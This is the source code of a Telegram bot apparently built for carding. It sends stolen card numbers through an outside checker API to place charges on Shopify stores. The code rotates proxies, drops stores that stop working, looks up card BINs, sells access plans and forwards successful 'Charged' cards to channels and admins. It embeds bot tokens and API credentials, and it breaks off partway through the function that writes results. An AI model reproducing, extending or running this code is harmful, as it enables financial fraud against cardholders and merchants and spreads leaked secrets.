#!/usr/bin/env python3
"""
Auto-install required modules
"""
import subprocess
import sys
import os

def install_required_modules():
    """Auto-install required Python modules"""
    required = [
        'telethon',
        'aiohttp',
        'aiofiles',
        'requests'
    ]
    
    installed = []
    failed = []
    
    print("🔧 Checking and installing required modules...")
    
    for module in required:
        try:
            __import__(module)
            print(f"✅ {module} is already installed")
            installed.append(module)
        except ImportError:
            print(f"📦 Installing {module}...")
            try:
                subprocess.check_call([
                    sys.executable, '-m', 'pip', 'install', module, 
                    '--quiet', '--no-cache-dir'
                ])
                print(f"✅ {module} installed successfully")
                installed.append(module)
            except Exception as e:
                print(f"❌ Failed to install {module}: {e}")
                failed.append(module)
    
    if failed:
        print(f"⚠️ Failed to install: {', '.join(failed)}")
        print("Please install them manually:")
        print(f"pip install {' '.join(failed)}")
    else:
        print("✅ All modules installed successfully!")
    
    return installed

# Run auto-install
install_required_modules()

import asyncio
import aiohttp
import aiofiles
import random
import time
import json
import re
import secrets
import csv
from datetime import datetime, timedelta
from telethon import TelegramClient, events, Button

# ---------- THREE API ENDPOINTS ----------
CHECKER_API_URLS = [
    'http://checker-production-674b.up.railway.app/shopify'
]

API_ID = 34235059
API_HASH = '02583737ab7de5ac4ef9f95d1e9b7ac5'
BOT_TOKEN = '8601681673:AAEwcLZGZ4DfVc_qKKZsu6B-fjj7e9ElYiY'
ADMIN_IDS = [7814400733]

# ---------- CHANNEL & SUPPORT ----------
HIT_CHANNEL = '@chatwithblacklisted'
MAIN_CHANNEL = '@blacklistedcarder011'
SUPPORT_CONTACTS = ['@blacklistedcarder1']

# ---------- BLACKLIST ----------
BANNED_FILE = 'banned.txt'
MAINTENANCE_FILE = 'maintenance.txt'

def is_admin(user_id):
    return user_id in ADMIN_IDS

def is_banned(user_id):
    banned = get_file_lines(BANNED_FILE)
    return str(user_id) in banned

def is_maintenance():
    return os.path.exists(MAINTENANCE_FILE)

def toggle_maintenance():
    if os.path.exists(MAINTENANCE_FILE):
        os.remove(MAINTENANCE_FILE)
        return False
    else:
        with open(MAINTENANCE_FILE, 'w') as f:
            f.write('maintenance')
        return True

PREMIUM_FILE = 'premium.txt'
SITES_FILE = 'sites.txt'
PROXY_FILE = 'proxy.txt'
CODES_FILE = 'codes.json'
WELCOME_IMAGE_PATH = 'afuona.jpg'
FEEDBACK_IMAGE_PATH = 'feedback.jpg'

def premium_emoji(text: str) -> str:
    emoji_map = {
        # Smileys & Emotions
        '☺️': '5857381037125931060',
        '🤩': '5233233516338101708',
        '👻': '5785114411324674221',
        
        # Smoking
        '🚬': '5426918614194218658',
        
        # Objects & Symbols
        '💎': '6266864696595323855',
        '👁': '6264695922794435129',
        '👑': '6267128480601741166',
        '💀': '6035168833226935497',
        '☠️': '6034868533408566781',
        '⚡': '5233460251956623349',
        '✅': '5233269937660769679',
        '🕷': '5233744737705409002',
        '🦅': '5233566771440530734',
        '👾': '5233261897481992251',
        '🐈‍⬛': '5233700761535264027',
        '🗑': '5213465688840087933',
        '📦': '5233575640547998646',
        
        # Warnings & Alerts
        '⚠️': '5213477830712632212',
        '🔥': '5213049150026818687',
        '🚀': '5213073897628378814',
        
        # Alternate emoji IDs for variety
        '💎_alt': '5233318384891869360',
        '💎_alt2': '5233715931359755052',
        '⚡_alt': '5233551730465060520',
        '✅_alt': '5233444360577628077',
        '✅_alt2': '5233228302247803017',
        '🔥_alt': '5233477204192540092',
        '👁_alt': '5791912648769539869',
    }
    for emoji, emoji_id in emoji_map.items():
        # Correct Telegram Premium emoji tag format
        text = text.replace(emoji, f'<tg-emoji emoji-id="{emoji_id}">{emoji}</tg-emoji>')
    return text

active_sessions = {}
user_main_menu = {}

_DEAD_INDICATORS = (
    'receipt id is empty', 'handle is empty', 'product id is empty',
    'tax amount is empty', 'payment method identifier is empty',
    'invalid url', 'error in 1st req', 'error in 1 req',
    'cloudflare', 'connection failed', 'timed out',
    'access denied', 'tlsv1 alert', 'ssl routines',
    'could not resolve', 'domain name not found',
    'name or service not known', 'openssl ssl_connect',
    'empty reply from server', 'httperror504', 'http error',
    'timeout', 'unreachable', 'ssl error',
    '502', '503', '504', '429', 'site error', 'bad gateway', 'service unavailable',
    'gateway timeout', 'network error', 'connection reset',
    'failed to detect product', 'failed to create checkout',
    'failed to tokenize card', 'failed to get proposal data',
    'submit rejected', 'submit rejected:', 'handle error', 'http 404',
    'delivery_delivery_line_detail_changed', 'delivery_address2_required',
    'url rejected', 'malformed input', 'amount_too_small', 'amount too small',
    'site dead', 'captcha_required', 'captcha required', 'site errors', 'failed',
    'all products sold out', 'no_session_token', 'tokenize_fail',
    'proxy dead', 'invalid proxy format', 'no proxy',
    'decision_rule_block', 'otp required',
)

# ========== CREDITS & MEMBERSHIP SYSTEM ==========
CREDITS_FILE = 'credits.json'
LOGS_CHANNEL = '@chatwithblacklisted'  # Logs channel for charged CCs

def load_credits():
    """Load user credits from file"""
    import os, json
    if not os.path.exists(CREDITS_FILE):
        return {}
    try:
        with open(CREDITS_FILE, 'r', encoding='utf-8') as f:
            return json.load(f)
    except:
        return {}

def save_credits(credits):
    """Save user credits to file"""
    import json
    with open(CREDITS_FILE, 'w', encoding='utf-8') as f:
        json.dump(credits, f, indent=2)

def get_user_credits(user_id):
    """Get user's credit balance"""
    credits = load_credits()
    return credits.get(str(user_id), 0)

def add_user_credits(user_id, amount):
    """Add credits to user"""
    credits = load_credits()
    user_id_str = str(user_id)
    credits[user_id_str] = credits.get(user_id_str, 0) + amount
    save_credits(credits)
    return credits[user_id_str]

def deduct_user_credits(user_id, amount):
    """Deduct credits from user (for CC checks)"""
    credits = load_credits()
    user_id_str = str(user_id)
    current = credits.get(user_id_str, 0)
    if current >= amount:
        credits[user_id_str] = current - amount
        save_credits(credits)
        return True
    return False

def get_membership_tier(user_id):
    """Get user's membership tier based on credits"""
    credits = get_user_credits(user_id)
    if credits >= 100000:
        return "Core Member 👑", credits
    elif credits >= 50000:
        return "Elite 💎", credits
    elif credits >= 1000:
        return "Pro 🔥", credits
    else:
        return "User 👤", credits

# ========== PROXY VALIDATION ==========
def validate_proxy_format(proxy):
    """Validate proxy format - supports multiple formats"""
    proxy = proxy.strip()
    
    # Format 1: ip:port
    if re.match(r'^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}:\d{1,5}$', proxy):
        return True
    
    # Format 2: ip:port:user:pass
    if re.match(r'^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}:\d{1,5}:[^:]+:[^:]+$', proxy):
        return True
    
    # Format 3: http://ip:port or https://ip:port
    if re.match(r'^https?://\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}:\d{1,5}', proxy):
        return True
    
    # Format 4: http://ip:port:user:pass or https://ip:port:user:pass
    if re.match(r'^https?://\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}:\d{1,5}:[^:]+:[^:]+', proxy):
        return True
    
    # Format 5: hostname:port
    if re.match(r'^[a-zA-Z0-9.-]+:\d{1,5}$', proxy):
        return True
    
    # Format 6: hostname:port:user:pass
    if re.match(r'^[a-zA-Z0-9.-]+:\d{1,5}:[^:]+:[^:]+$', proxy):
        return True
    
    return False

def normalize_proxy(proxy):
    """Normalize proxy to standard format"""
    proxy = proxy.strip()
    
    # Remove http:// or https://
    if proxy.startswith('http://'):
        proxy = proxy[7:]
    elif proxy.startswith('https://'):
        proxy = proxy[8:]
    
    return proxy

async def test_proxy(proxy):
    """Test if proxy is working"""
    test_card = "5154623245618097|03|2032|156"
    test_site_url = "riverbendhomedev.myshopify.com"
    try:
        params = {'cc': test_card, 'site': test_site_url, 'proxy': proxy}
        timeout = aiohttp.ClientTimeout(total=60)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(CHECKER_API_URLS[0], params=params) as resp:
                raw = await resp.json(content_type=None)
        
        response_msg = raw.get('Response', '').lower()
        status = raw.get('Status', False)
        
        if 'proxy dead' in response_msg or 'invalid proxy format' in response_msg or 'no proxy' in response_msg:
            return {'proxy': proxy, 'status': 'dead'}
        elif status is True or 'order placed' in response_msg:
            return {'proxy': proxy, 'status': 'alive'}
        else:
            return {'proxy': proxy, 'status': 'alive'}
    except Exception as e:
        return {'proxy': proxy, 'status': 'dead'}

async def send_charged_log(user_id, result, username, bot):
    """Send formatted charged CC notification to logs channel"""
    try:
        current_date = datetime.now().strftime("%d/%m/%Y %H:%M:%S")
        price = result.get('price', '0.01')
        gateway = result.get('gateway', 'Unknown')
        
        log_message = f"""[ 𖥷iТ ] ⚡ CHARGED 💎
Gate 🛒 {gateway} 🛒
Raw 📊 ORDER_PAID | {price} USD
User 👤 {username if username else f'ID: {user_id}'} 👑 (CᴏƦᴇ)

━━━━━━━━━━━━━━━━━
💳 Card: <code>{result['card']}</code>
📝 Response: {result['message'][:100]}
💰 Amount: ${price}
⏱️ Time: {current_date}
━━━━━━━━━━━━━━━━━"""
        
        await bot.send_message(LOGS_CHANNEL, premium_emoji(log_message), parse_mode='html')
    except Exception as e:
        print(f"Error sending log: {e}")


def get_main_menu_keyboard():
    return [
        [Button.inline("🎯 Commands", b"show_commands")],
        [Button.inline("📊 My Stats", b"refresh_stats")],
        [Button.url("🌟 Channel", f"https://t.me/{MAIN_CHANNEL.replace('@', '')}")]
    ]

def get_commands_keyboard():
    return [
        [Button.inline("🔙 Back", b"main_menu")]
    ]

def get_file_lines(filepath):
    if not os.path.exists(filepath):
        return []
    try:
        with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
            return [line.strip() for line in f if line.strip()]
    except Exception:
        return []

def load_premium_users():
    return get_file_lines(PREMIUM_FILE)

def load_sites():
    return get_file_lines(SITES_FILE)

def load_proxies():
    return get_file_lines(PROXY_FILE)

def is_premium(user_id):
    premium_users = load_premium_users()
    return str(user_id) in premium_users

def save_sites(sites):
    with open(SITES_FILE, 'w', encoding='utf-8') as f:
        for site in sites:
            f.write(f"{site}\n")

def save_proxies(proxies):
    with open(PROXY_FILE, 'w', encoding='utf-8') as f:
        for proxy in proxies:
            f.write(f"{proxy}\n")

# ---------- PLAN & CODE SYSTEM ----------
PLANS = {
    'free':   {'max_checks': 0,  'duration_days': 0},
    '7d':     {'max_checks': 0,   'duration_days': 7},
    '30d':    {'max_checks': 0,   'duration_days': 30},
    'unlimited': {'max_checks': 0, 'duration_days': 365 * 10},
}

def load_codes():
    if not os.path.exists(CODES_FILE):
        return {}
    with open(CODES_FILE, 'r', encoding='utf-8') as f:
        return json.load(f)

def save_codes(codes):
    with open(CODES_FILE, 'w', encoding='utf-8') as f:
        json.dump(codes, f, indent=2)

def generate_code(plan: str) -> str:
    codes = load_codes()
    code = secrets.token_hex(6).upper()
    while code in codes:
        code = secrets.token_hex(6).upper()
    codes[code] = {
        'plan': plan,
        'used': False,
        'used_by': None,
        'created_at': datetime.now().isoformat()
    }
    save_codes(codes)
    return code

def redeem_code(user_id: int, code: str) -> bool:
    codes = load_codes()
    if code not in codes or codes[code]['used']:
        return False
    plan = codes[code]['plan']
    codes[code]['used'] = True
    codes[code]['used_by'] = str(user_id)
    save_codes(codes)

    user_file = f"user_{user_id}.json"
    if os.path.exists(user_file):
        with open(user_file, 'r', encoding='utf-8') as f:
            user_data = json.load(f)
    else:
        user_data = {}
    user_data['plan'] = plan
    user_data['plan_expiry'] = (datetime.now() + timedelta(days=PLANS[plan]['duration_days'])).isoformat()
    user_data['daily_checks'] = 0
    user_data['last_check_date'] = datetime.now().date().isoformat()
    with open(user_file, 'w', encoding='utf-8') as f:
        json.dump(user_data, f, indent=2)

    premium_users = load_premium_users()
    if str(user_id) not in premium_users:
        with open(PREMIUM_FILE, 'a', encoding='utf-8') as f:
            f.write(f"{user_id}\n")
    return True

def get_user_plan(user_id: int):
    user_file = f"user_{user_id}.json"
    if not os.path.exists(user_file):
        return 'free'
    with open(user_file, 'r', encoding='utf-8') as f:
        data = json.load(f)
    return data.get('plan', 'free')

# ---------- NO LIMIT ----------
def can_user_check(user_id: int) -> bool:
    return True

def increment_user_checks(user_id: int):
    user_file = f"user_{user_id}.json"
    if not os.path.exists(user_file):
        return
    with open(user_file, 'r', encoding='utf-8') as f:
        data = json.load(f)
    today = datetime.now().date().isoformat()
    if data.get('last_check_date') != today:
        data['daily_checks'] = 0
        data['last_check_date'] = today
    data['daily_checks'] = data.get('daily_checks', 0) + 1
    with open(user_file, 'w', encoding='utf-8') as f:
        json.dump(data, f, indent=2)

# --------------------------------------

async def get_user_stats_text(user_id, username):
    user_file = f"user_{user_id}.json"
    user_data = {}
    if os.path.exists(user_file):
        with open(user_file, 'r', encoding='utf-8') as f:
            user_data = json.load(f)
    
    total_checks = user_data.get('total_checks', 0)
    successful_checks = user_data.get('successful_checks', 0)
    sites_count = len(load_sites())
    proxies_count = len(load_proxies())
    
    plan = get_user_plan(user_id)
    expiry = user_data.get('plan_expiry', '')
    if expiry:
        try:
            expiry_date = datetime.fromisoformat(expiry)
            days_left = (expiry_date - datetime.now()).days
            plan_display = f"{plan} ({days_left}d)"
        except:
            plan_display = plan
    else:
        plan_display = plan if plan != 'free' else '🆓'
    
    text = f"""✨ 𝗪𝗲𝗹𝗰𝗼𝗺𝗲, @{username}! ✨

━━━━━━━━━━━━━━━━━
💠 𝗔𝗖𝗖𝗢𝗨𝗡𝗧 𝗗𝗘𝗧𝗔𝗜𝗟𝗦
━━━━━━━━━━━━━━━━━

📝 𝗣𝗹𝗮𝗻     → {plan_display}
🌐 𝗦𝗶𝘁𝗲𝘀    → {sites_count}
🔌 𝗣𝗿𝗼𝘅𝗶𝗲𝘀  → {proxies_count}
💥 𝗛𝗶𝘁𝘀     → {successful_checks}
📈 𝗧𝗼𝘁𝗮𝗹    → {total_checks}

━━━━━━━━━━━━━━━━━
💡 𝗠𝗮𝗱𝗲 𝗯𝘆: @blacklistedcarder1
━━━━━━━━━━━━━━━━━"""
    
    return text

async def save_user_stats(user_id, was_successful=False):
    user_file = f"user_{user_id}.json"
    user_data = {}
    if os.path.exists(user_file):
        with open(user_file, 'r', encoding='utf-8') as f:
            user_data = json.load(f)
    
    user_data['total_checks'] = user_data.get('total_checks', 0) + 1
    if was_successful:
        user_data['successful_checks'] = user_data.get('successful_checks', 0) + 1
    
    with open(user_file, 'w', encoding='utf-8') as f:
        json.dump(user_data, f, indent=2)

async def create_user_if_not_exists(user_id, username):
    if is_banned(user_id):
        return
    user_file = f"user_{user_id}.json"
    if not os.path.exists(user_file):
        user_data = {
            'user_id': user_id,
            'username': username,
            'registered_at': datetime.now().isoformat(),
            'total_checks': 0,
            'successful_checks': 0,
            'plan': 'free',
            'plan_expiry': None,
            'daily_checks': 0,
            'last_check_date': datetime.now().date().isoformat(),
            'last_check_time': None
        }
        with open(user_file, 'w', encoding='utf-8') as f:
            json.dump(user_data, f, indent=2)

async def get_bin_info(card_number):
    try:
        bin_number = card_number[:6]
        timeout = aiohttp.ClientTimeout(total=10)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(f'https://bins.antipublic.cc/bins/{bin_number}') as res:
                if res.status != 200:
                    return '-', '-', '-', '-', '-', ''
                response_text = await res.text()
                try:
                    data = json.loads(response_text)
                    brand = data.get('brand', '-')
                    bin_type = data.get('type', '-')
                    level = data.get('level', '-')
                    bank = data.get('bank', '-')
                    country = data.get('country_name', '-')
                    flag = data.get('country_flag', '')
                    return brand, bin_type, level, bank, country, flag
                except:
                    return '-', '-', '-', '-', '-', ''
    except:
        return '-', '-', '-', '-', '-', ''

def extract_cc(text):
    pattern = r'(\d{15,16})\|(\d{2})\|(\d{2,4})\|(\d{3,4})'
    matches = re.findall(pattern, text)
    cards = []
    for match in matches:
        card, month, year, cvv = match
        if len(year) == 2:
            year = '20' + year
        cards.append(f"{card}|{month}|{year}|{cvv}")
    return cards

def is_dead_site_error(error_msg):
    if not error_msg:
        return True
    error_lower = str(error_msg).lower()
    return any(keyword in error_lower for keyword in _DEAD_INDICATORS)

# ========== PROXY AUTO-DETECT & FORMAT CONVERSION ==========
def detect_and_convert_proxy(proxy):
    """Auto-detect proxy format and convert to standard format"""
    if not proxy:
        return None
    
    proxy = proxy.strip()
    
    # Remove protocol if present
    if proxy.startswith('http://'):
        proxy = proxy[7:]
    elif proxy.startswith('https://'):
        proxy = proxy[8:]
    
    # Format 1: ip:port
    if re.match(r'^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}:\d{1,5}$', proxy):
        return proxy
    
    # Format 2: ip:port:user:pass
    if re.match(r'^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}:\d{1,5}:[^:]+:[^:]+$', proxy):
        return proxy
    
    # Format 3: hostname:port
    if re.match(r'^[a-zA-Z0-9.-]+:\d{1,5}$', proxy):
        return proxy
    
    # Format 4: hostname:port:user:pass
    if re.match(r'^[a-zA-Z0-9.-]+:\d{1,5}:[^:]+:[^:]+$', proxy):
        return proxy
    
    # If no format matched, try to extract IP:port
    parts = proxy.split(':')
    if len(parts) >= 2:
        ip_or_host = parts[0]
        port = parts[1]
        
        # If has user:pass
        if len(parts) >= 4:
            user = parts[2]
            password = ':'.join(parts[3:])  # In case password has ':'
            return f"{ip_or_host}:{port}:{user}:{password}"
        else:
            return f"{ip_or_host}:{port}"
    
    return proxy

# ---------- CHECK WITH MULTI-API AND DECLINE FIRST ----------
async def check_card(card, site, proxy, api_urls=None, retry_without_proxy=True):
    if api_urls is None:
        api_urls = CHECKER_API_URLS
    
    # Auto-detect and convert proxy format
    if proxy:
        proxy = detect_and_convert_proxy(proxy)
    
    last_error = None
    proxy_error_count = 0
    
    for api_url in api_urls:
        try:
            parts = card.split('|')
            if len(parts) != 4:
                return {'status': 'Invalid Format', 'message': 'Invalid card format', 'card': card}

            params = {
                'cc': card,
                'site': site,
                'proxy': proxy
            }
            timeout = aiohttp.ClientTimeout(total=120)
            async with aiohttp.ClientSession(timeout=timeout) as session:
                async with session.get(api_url, params=params) as resp:
                    raw = await resp.json(content_type=None)

            response_msg = raw.get('Response', '')
            price = raw.get('Price', '-')
            gate = raw.get('Gateway', 'shopiii')
            status = raw.get('Status', False)

            response_lower = str(response_msg).lower()

            # Check if proxy error
            proxy_error_keywords = ['proxy dead', 'invalid proxy format', 'no proxy', 'proxy error', 'proxy connection', 'proxy timeout', 'proxy refused']
            if proxy and any(kw in response_lower for kw in proxy_error_keywords):
                proxy_error_count += 1
                last_error = response_msg
                # If proxy error and we can retry without proxy, continue to next API
                if retry_without_proxy and proxy_error_count <= 2:
                    continue
            
            if any(kw in response_lower for kw in ['declined', 'card_declined', 'decision_rule_block', 'otp required']):
                return {'status': 'Dead', 'message': response_msg, 'card': card, 'site': site, 'gateway': gate, 'price': price, 'raw_response': raw}

            # Refined Charged status logic: avoid "generic" errors being marked as Charged
            is_charged = status is True or any(kw in response_lower for kw in ['order placed', 'order_completed', 'order completed', 'payment successful', 'thank you']) or '💎' in response_msg
            if is_charged and 'generic' not in response_lower:
                return {'status': 'Charged', 'message': response_msg, 'card': card, 'site': site, 'gateway': gate, 'price': price, 'raw_response': raw}

            if any(kw in response_lower for kw in ['approved', 'insufficient', 'invalid_cvv', 'incorrect_cvv', 'invalid_cvc', 'incorrect_cvc', 'incorrect_zip', 'cvv']):
                return {'status': 'Approved', 'message': response_msg, 'card': card, 'site': site, 'gateway': gate, 'price': price, 'raw_response': raw}

            elif is_dead_site_error(response_msg):
                last_error = response_msg
                continue

            else:
                return {'status': 'Dead', 'message': response_msg, 'card': card, 'site': site, 'gateway': gate, 'price': price, 'raw_response': raw}

        except asyncio.TimeoutError:
            last_error = 'Request timeout'
            continue
        except Exception as e:
            error_msg = str(e)
            if is_dead_site_error(error_msg):
                last_error = error_msg
                continue
            return {'status': 'Dead', 'message': error_msg, 'card': card, 'site': site, 'gateway': 'Unknown', 'price': '-', 'raw_response': None}

    # If we had proxy errors and haven't retried without proxy, retry now
    if proxy_error_count > 0 and retry_without_proxy and proxy:
        print(f"🔄 Retrying CC check without proxy (had {proxy_error_count} proxy errors)...")
        return await check_card(card, site, None, api_urls, retry_without_proxy=False)
    
    return {'status': 'Dead', 'message': f'{last_error}', 'card': card, 'site': site, 'gateway': 'Unknown', 'price': '-', 'raw_response': None}

async def remove_dead_site(site):
    """Auto-remove dead site from sites.txt"""
    try:
        sites = load_sites()
        if site in sites:
            sites.remove(site)
            save_sites(sites)
            print(f"🗑️ Auto-removed dead site: {site}")
    except:
        pass

async def check_card_with_retry(card, sites, proxies, max_retries=4):
    last_result = None
    if not sites:
        return {'status': 'Dead', 'message': 'No sites available', 'card': card}
    
    for attempt in range(max_retries):
        site = random.choice(sites)
        proxy = random.choice(proxies) if proxies else None
        result = await check_card(card, site, proxy)

        # If it's a valid response (Charged, Approved, or a clear Dead card), return it
        if result.get('status') in ['Charged', 'Approved']:
            return result
        
        # If it's a clear "Dead" card (not a site error), return it
        if result.get('status') == 'Dead' and not is_dead_site_error(result.get('message')):
            return result

        # Auto-remove trash site and retry
        if is_dead_site_error(result.get('message')):
            await remove_dead_site(site)
            # Update local sites list so we don't pick it again in the same retry loop
            if site in sites: sites.remove(site)
            if not sites: 
                # If no more sites in local list, reload from file in case others were added
                sites = load_sites()
                if not sites: break
            continue

        last_result = result
        if attempt < max_retries - 1:
            await asyncio.sleep(0.5)

    if last_result:
        return last_result
    
    # Fallback with site context
    site = sites[0] if sites else "Unknown"
    return {'status': 'Dead', 'message': 'All retries failed', 'card': card, 'site': site, 'gateway': 'Unknown', 'price': '-', 'raw_response': None}

async def test_site(site, proxy):
    test_card = "5154623245618097|03|2032|156"
    try:
        params = {'cc': test_card, 'site': site, 'proxy': proxy}
        timeout = aiohttp.ClientTimeout(total=60)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(CHECKER_API_URLS[0], params=params) as resp:
                raw = await resp.json(content_type=None)
        
        response_msg = raw.get('Response', '').lower()
        status = raw.get('Status', False)
        
        if status is True or 'order placed' in response_msg or 'order_completed' in response_msg:
            return {'site': site, 'status': 'alive'}
        else:
            return {'site': site, 'status': 'dead'}
    except:
        return {'site': site, 'status': 'dead'}

async def test_proxy(proxy):
    test_card = "5154623245618097|03|2032|156"
    test_site_url = "riverbendhomedev.myshopify.com"
    try:
        params = {'cc': test_card, 'site': test_site_url, 'proxy': proxy}
        timeout = aiohttp.ClientTimeout(total=60)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(CHECKER_API_URLS[0], params=params) as resp:
                raw = await resp.json(content_type=None)
        
        response_msg = raw.get('Response', '').lower()
        status = raw.get('Status', False)
        
        if 'proxy dead' in response_msg or 'invalid proxy format' in response_msg or 'no proxy' in response_msg:
            return {'proxy': proxy, 'status': 'dead'}
        elif status is True or 'order placed' in response_msg:
            return {'proxy': proxy, 'status': 'alive'}
        else:
            return {'proxy': proxy, 'status': 'alive'}
    except Exception as e:
        return {'proxy': proxy, 'status': 'dead'}

async def check_api_health(api_url):
    test_card = "5154623245618097|03|2032|156"
    test_site = "riverbendhomedev.myshopify.com"
    test_proxy = "192.168.1.1:8080"
    try:
        params = {'cc': test_card, 'site': test_site, 'proxy': test_proxy}
        timeout = aiohttp.ClientTimeout(total=10)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(api_url, params=params) as resp:
                if resp.status == 200:
                    return True
                return False
    except:
        return False

# ---------- LEADERBOARD SYSTEM ----------
async def get_leaderboard():
    user_files = [f for f in os.listdir('.') if f.startswith('user_') and f.endswith('.json')]
    users = []
    for fname in user_files:
        try:
            with open(fname, 'r', encoding='utf-8') as f:
                data = json.load(f)
                uid = data.get('user_id')
                username = data.get('username', str(uid))
                checks = data.get('total_checks', 0)
                hits = data.get('successful_checks', 0)
                premium = "⭐" if str(uid) in load_premium_users() else ""
                plan = data.get('plan', 'free')
                users.append((uid, username, checks, hits, premium, plan))
        except Exception:
            continue
    users.sort(key=lambda x: x[3], reverse=True)
    return users[:10]

# ---------- HIT SENDING (WITHOUT API DISPLAY) ----------
async def send_realtime_hit(user_id, result, hit_type, username):
    if hit_type == 'Charged':
        emoji = "✅"
        status_text = "𝐂𝐡𝐚𝐫𝐠𝐞𝐝"
    elif hit_type == 'Approved':
        msg_lower = result['message'].lower()
        if 'insufficient' in msg_lower or 'approved' in msg_lower:
            emoji = "🔥"
            status_text = "𝐋𝐢𝐯𝐞"
        else:
            return
    else:
        return

    brand, bin_type, level, bank, country, flag = await get_bin_info(result['card'].split('|')[0])
    current_date = datetime.now().strftime("%d/%m/%Y %H:%M:%S")

    # Particle system effect for Charged hits
    particle = "🚀🚀🚀🚀🚀\n" if hit_type == 'Charged' else ""
    
    user_message = f"""{particle}<b>{emoji} {status_text} DETECTED</b>
━━━━━━━━━━━━━━━━━
💳 <b>Card:</b> <code>{result['card']}</code>
📝 <b>Resp:</b> <code>{result['message'][:60]}</code>
🌐 <b>Gate:</b> {result.get('gateway', 'Unknown')} | 💰 <b>Amt:</b> ${result.get('price', '0.00')}
━━━━━━━━━━━━━━━━━
🏦 <b>Bin:</b> {brand} | {bin_type} | {level}
🌍 <b>Bank:</b> {bank} | {country} {flag}
━━━━━━━━━━━━━━━━━"""

    try:
        await bot.send_message(user_id, premium_emoji(user_message), parse_mode='html')
    except:
        pass

    channel_msg = f"""{particle}<b>{emoji} NEW HIT DETECTED</b>
━━━━━━━━━━━━━━━━━
💰 <b>Amt:</b> ${result.get('price', '0.00')} | 📝 <b>Stat:</b> {status_text}
👤 <b>User:</b> @{username if username else 'N/A'}
🌐 <b>Gate:</b> {result.get('gateway', 'Unknown')}
⏱️ <b>Time:</b> {current_date}
━━━━━━━━━━━━━━━━━"""
    
    try:
        await bot.send_message(HIT_CHANNEL, premium_emoji(channel_msg), parse_mode='html')
    except:
        pass

    if hit_type == 'Charged':
        admin_msg = f"""🔔━━━━━━━━━━━━━━━━━🔔
💠 𝗦𝗜𝗟𝗘𝗡𝗧 𝗔𝗗𝗠𝗜𝗡 𝗡𝗢𝗧𝗜𝗙𝗜𝗖𝗔𝗧𝗜𝗢𝗡
🔔━━━━━━━━━━━━━━━━━🔔

💳 𝗖𝗮𝗿𝗱: <code>{result['card']}</code>
💰 𝗔𝗺𝗼𝘂𝗻𝘁: ${result.get('price', '0.00')}
📝 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲: {result['message'][:100]}
🌐 𝗚𝗮𝘁𝗲𝘄𝗮𝘆: {result.get('gateway', 'Unknown')}
👤 𝗨𝘀𝗲𝗿: <code>{user_id}</code> (@{username if username else 'N/A'})
⏱️ 𝗧𝗶𝗺𝗲: {current_date}

✨━━━━━━━━━━━━━━━━━✨
💠 𝗕𝗜𝗡 𝗜𝗡𝗙𝗢𝗥𝗠𝗔𝗧𝗜𝗢𝗡
✨━━━━━━━━━━━━━━━━━✨
🏦 𝗕𝗿𝗮𝗻𝗱: {brand}
📊 𝗧𝘆𝗽𝗲: {bin_type}
💎 𝗟𝗲𝘃𝗲𝗹: {level}
🏛️ 𝗕𝗮𝗻𝗸: {bank}
🌍 𝗖𝗼𝘂𝗻𝘁𝗿𝘆: {country} {flag}
🔔━━━━━━━━━━━━━━━━━🔔"""
        for admin_id in ADMIN_IDS:
            if admin_id != user_id:
                try:
                    await bot.send_message(admin_id, premium_emoji(admin_msg), parse_mode='html')
                except:
                    pass

# ---------- PROGRESS AND FINAL ----------
async def update_progress(user_id, message_id, results, current_attempt_count):
    elapsed = int(time.time() - results['start_time'])
    hours = elapsed // 3600
    minutes = (elapsed % 3600) // 60
    seconds = elapsed % 60

    gateway = results['charged'][0]['gateway'] if results['charged'] else (results['approved'][0]['gateway'] if results['approved'] else 'Unknown')

    progress_text = f"""<b>💠 PROGRESS UPDATE</b>
━━━━━━━━━━━━━━━━━
✅ <b>Chg:</b> {len(results['charged'])} | 🔥 <b>Live:</b> {len(results['approved'])} | ❌ <b>Dead:</b> {len(results['dead'])}
📊 <b>Prog:</b> {current_attempt_count}/{results['total']} | 🌐 <b>Gate:</b> {gateway}
⏱️ <b>Time:</b> {hours}h {minutes}m {seconds}s
━━━━━━━━━━━━━━━━━"""

    buttons = [
        [Button.inline("⏸️ Pause", b"pause"), Button.inline("▶️ Resume", b"resume")],
        [Button.inline("🛑 Stop", b"stop")]
    ]

    try:
        await bot.edit_message(user_id, message_id, premium_emoji(progress_text), buttons=buttons, parse_mode='html')
    except:
        pass

async def send_final_results(user_id, results):
    elapsed = int(time.time() - results['start_time'])
    hours = elapsed // 3600
    minutes = (elapsed % 3600) // 60
    seconds = elapsed % 60

    hits_text = ""
    if results['charged']:
        for r in results['charged'][:5]:
            hits_text += f"✅ <code>{r['card']}</code>\n"
    if results['approved']:
        for r in results['approved'][:5]:
            hits_text += f"🔥 <code>{r['card']}</code>\n"

    if not hits_text:
        hits_text = "No hits found"

    gateway = results['charged'][0]['gateway'] if results['charged'] else (results['approved'][0]['gateway'] if results['approved'] else 'Unknown')

    summary = f"""<b>💠 FINAL RESULTS</b>
━━━━━━━━━━━━━━━━━
✅ <b>Chg:</b> {len(results['charged'])} | 🔥 <b>Live:</b> {len(results['approved'])} | ❌ <b>Dead:</b> {len(results['dead'])}
🌐 <b>Gate:</b> {gateway} | ⏱️ <b>Time:</b> {hours}h {minutes}m {seconds}s
━━━━━━━━━━━━━━━━━
<b>💠 HITS FOUND</b>
{hits_text}
━━━━━━━━━━━━━━━━━"""

    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"shopiii_{user_id}_{timestamp}.txt"

    async with aiofiles.open(filename, 'w') as f:
        await f.write("=" * 70 + "\n")
        await f.write("⚡ CC CHECKER RESULTS \n")
        await f.write("Format: CC | Gateway | Price | Message | Site\n")
        await f.write("=" * 70 + "\n\n")

        await f.write(f"✅ CHARGED ({len(results['charged'])}):\n")
